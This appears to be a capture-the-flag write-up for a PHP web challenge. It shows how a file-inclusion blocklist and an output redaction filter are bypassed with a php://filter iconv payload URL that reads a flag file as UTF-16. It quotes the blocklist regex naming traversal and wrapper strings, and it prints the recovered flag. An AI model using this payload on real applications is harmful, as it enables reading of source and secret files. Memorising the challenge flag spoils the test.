# Open Book: Redacted Writeup

*web: medium*

## 1. Initial Recon

same handbook as open book but compliance got involved. the home page says the page name is validated against a blocklist and the output goes through a data-loss filter. runbook still says the secret is `/var/www/flag.php` above the web root.

![redacted home](screenshots/01-home.png)

the router now checks:

```php
if (!is_string($page) || preg_match('#\.\.|/etc|/proc|base64|string\.|dechunk|data:|expect://#i', $page))
```

and after the include:

```php
$body = preg_replace('/rectf26\{[^}]*\}/', 'rectf26{redacted}', $body);
```

## 2. Trying the Old Trick

`../` is blocked, but absolute paths are not. so `page=/var/www/flag` works and includes `/var/www/flag.php`, but its output gets rewritten to `rectf26{redacted}`. useless.

![redacted output](screenshots/02-redacted.png)

`base64` filter is also blocked (`base64` is in the blocklist) so `convert.base64-encode` is out. but `convert.iconv` is not in the list.

## 3. Iconv Filter

used `php://filter` with an iconv filter to change the encoding of the output, so the regex never sees a literal `rectf26{...}` to replace:

```
http://localhost:8081/?page=php://filter/convert.iconv.UTF-8.UTF-16/resource=/var/www/flag
```

the router appends `.php` so it reads `/var/www/flag.php` and returns it as UTF-16 bytes. the flag string is not matched by the preg_replace anymore.

![iconv response](screenshots/03-iconv-response.png)

saved the response and decoded it:

```
$ iconv -f UTF-16 -t UTF-8 out.bin
rectf26{th3_f1lt3r_r3writ3s_wh4t_1t_s33s}
```

the filter only rewrites what it sees, so just make it not see the flag.

```
rectf26{th3_f1lt3r_r3writ3s_wh4t_1t_s33s}
```
